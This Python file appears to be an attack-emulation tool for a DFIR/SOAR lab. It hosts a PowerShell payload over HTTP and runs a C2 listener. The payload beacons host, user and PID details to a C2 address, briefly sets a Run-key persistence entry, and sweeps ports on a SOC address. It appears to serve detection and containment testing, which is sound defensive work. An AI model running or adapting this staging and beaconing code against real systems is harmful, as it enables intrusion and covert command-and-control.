import argparse
import http.server
import socket
import sys
import threading
import time
from datetime import datetime


def ts() -> str:
    return datetime.now().strftime("%H:%M:%S")


def build_payload(c2_host: str, c2_port: int, soc_ip: str) -> bytes:
    script = f"""$c2Host = "{c2_host}"
$c2Port = {c2_port}
$socIp = "{soc_ip}"
Write-Output "[PAYLOAD] Started in PID $PID on $env:COMPUTERNAME"

function Send-Beacon([int]$seq, [string]$stage) {{
    $client = New-Object System.Net.Sockets.TCPClient($c2Host, $c2Port)
    $stream = $client.GetStream()
    $msg = "BEACON|seq=$seq|host=$env:COMPUTERNAME|pid=$PID|user=$env:USERNAME|stage=$stage`n"
    $bytes = [Text.Encoding]::ASCII.GetBytes($msg)
    $stream.Write($bytes, 0, $bytes.Length)
    $stream.Flush()
    $client.Close()
}}

try {{
    Send-Beacon -seq 1 -stage "INITIAL_CALLBACK"
    Write-Output "[PAYLOAD] Beacon #1 -> C2 $c2Host`:$c2Port CONNECTED"
}} catch {{
    Write-Output "[PAYLOAD] Beacon #1 -> BLOCKED ($($_.Exception.Message))"
}}

reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v "AutoDFIR_Demo" /t REG_SZ /d "calc.exe" /f | Out-Null
reg delete "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v "AutoDFIR_Demo" /f | Out-Null
1..25 | ForEach-Object {{ $s = New-Object System.Net.Sockets.TcpClient; $null = $s.BeginConnect($socIp, (3200 + $_), $null, $null) }}

for ($i = 2; $i -le 12; $i++) {{
    Start-Sleep -Seconds 3
    try {{
        Send-Beacon -seq $i -stage "HEARTBEAT"
        Write-Output "[PAYLOAD] Beacon #$i -> C2 $c2Host`:$c2Port CONNECTED"
    }} catch {{
        Write-Output "[PAYLOAD] Beacon #$i -> BLOCKED BY SELECTIVE CONTAINMENT"
    }}
}}
Write-Output "[PAYLOAD] Emulation complete (PID $PID)"
"""
    return script.encode("ascii")


class C2State:
    def __init__(self, timeout: float) -> None:
        self.timeout = timeout
        self.lock = threading.Lock()
        self.last_beacon: float | None = None
        self.lost_reported = False
        self.stop_event = threading.Event()

    def record_beacon(self, line: str) -> None:
        with self.lock:
            self.last_beacon = time.monotonic()
            self.lost_reported = False
        print(f"[{ts()}] [C2] [+] SESSION ACTIVE | {line}", flush=True)

    def watchdog(self) -> None:
        while not self.stop_event.wait(0.5):
            should_report = False
            with self.lock:
                if (
                    self.last_beacon is not None
                    and not self.lost_reported
                    and (time.monotonic() - self.last_beacon) >= self.timeout
                ):
                    self.lost_reported = True
                    should_report = True
            if should_report:
                print(
                    f"[{ts()}] [C2] [!] HEARTBEAT LOST (>{self.timeout:.1f}s) -- "
                    "C2 CHANNEL SEVERED BY DEFENSE BARRIER",
                    flush=True,
                )


def make_http_handler(payload: bytes):
    class StagingHandler(http.server.BaseHTTPRequestHandler):
        def do_GET(self) -> None:
            if self.path.split("?", 1)[0] == "/payload.ps1":
                self.send_response(200)
                self.send_header("Content-Type", "text/plain; charset=us-ascii")
                self.send_header("Content-Length", str(len(payload)))
                self.end_headers()
                self.wfile.write(payload)
                print(
                    f"[{ts()}] [STAGE] {self.client_address[0]} GET /payload.ps1 -> "
                    f"200 OK ({len(payload)} bytes)",
                    flush=True,
                )
            else:
                self.send_response(404)
                self.end_headers()
                print(
                    f"[{ts()}] [STAGE] {self.client_address[0]} GET {self.path} -> 404",
                    flush=True,
                )

        def log_message(self, format: str, *args) -> None:
            return

    return StagingHandler


def run_c2_listener(bind: str, port: int, state: C2State, srv_holder: list[socket.socket]) -> None:
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sock.bind((bind, port))
    sock.listen(16)
    sock.settimeout(0.5)
    srv_holder.append(sock)
    try:
        while not state.stop_event.is_set():
            try:
                conn, addr = sock.accept()
            except socket.timeout:
                continue
            except OSError:
                break
            with conn:
                conn.settimeout(2.0)
                try:
                    data = conn.recv(1024).decode("ascii", errors="replace").strip()
                except OSError:
                    data = ""
                if data:
                    state.record_beacon(f"{addr[0]}:{addr[1]} | {data}")
                else:
                    state.record_beacon(f"{addr[0]}:{addr[1]} | EMPTY_PROBE")
    finally:
        sock.close()


def main() -> int:
    parser = argparse.ArgumentParser(
        description="AutoDFIR-SOAR benign Attacker Staging & C2 Beacon emulator"
    )
    parser.add_argument("--bind", default="127.0.0.1")
    parser.add_argument("--http-port", type=int, default=8080)
    parser.add_argument("--c2-port", type=int, default=4444)
    parser.add_argument("--c2-host", default="10.0.2.2")
    parser.add_argument("--soc-ip", default="192.168.99.10")
    parser.add_argument("--timeout", type=float, default=7.0)
    args = parser.parse_args()

    payload = build_payload(args.c2_host, args.c2_port, args.soc_ip)
    state = C2State(args.timeout)
    srv_holder: list[socket.socket] = []

    try:
        http_srv = http.server.ThreadingHTTPServer(
            (args.bind, args.http_port), make_http_handler(payload)
        )
    except OSError as exc:
        print(f"[{ts()}] [ERROR] Cannot bind HTTP server on {args.bind}:{args.http_port}: {exc}", file=sys.stderr)
        return 1

    try:
        c2_thread = threading.Thread(
            target=run_c2_listener,
            args=(args.bind, args.c2_port, state, srv_holder),
            daemon=True,
        )
        probe_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        probe_sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        probe_sock.bind((args.bind, args.c2_port))
        probe_sock.close()
    except OSError as exc:
        http_srv.server_close()
        print(f"[{ts()}] [ERROR] Cannot bind C2 listener on {args.bind}:{args.c2_port}: {exc}", file=sys.stderr)
        return 1

    http_thread = threading.Thread(target=http_srv.serve_forever, daemon=True)
    wd_thread = threading.Thread(target=state.watchdog, daemon=True)

    http_thread.start()
    c2_thread.start()
    wd_thread.start()

    print(
        f"[{ts()}] [INIT] Attacker Staging HTTP : http://{args.bind}:{args.http_port}/payload.ps1 "
        f"(guest URL: http://{args.c2_host}:{args.http_port}/payload.ps1)",
        flush=True,
    )
    print(
        f"[{ts()}] [INIT] Attacker C2 Listener  : tcp://{args.bind}:{args.c2_port} "
        f"(heartbeat timeout={args.timeout:.1f}s)",
        flush=True,
    )
    print(f"[{ts()}] [INIT] Waiting for victim callback (Ctrl+C to stop)...", flush=True)

    try:
        while True:
            time.sleep(0.5)
    except KeyboardInterrupt:
        print(f"\n[{ts()}] [STOP] Shutting down emulator...", flush=True)
    finally:
        state.stop_event.set()
        http_srv.shutdown()
        http_srv.server_close()
        for s in srv_holder:
            try:
                s.close()
            except OSError:
                pass
        c2_thread.join(timeout=2.0)
        http_thread.join(timeout=2.0)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
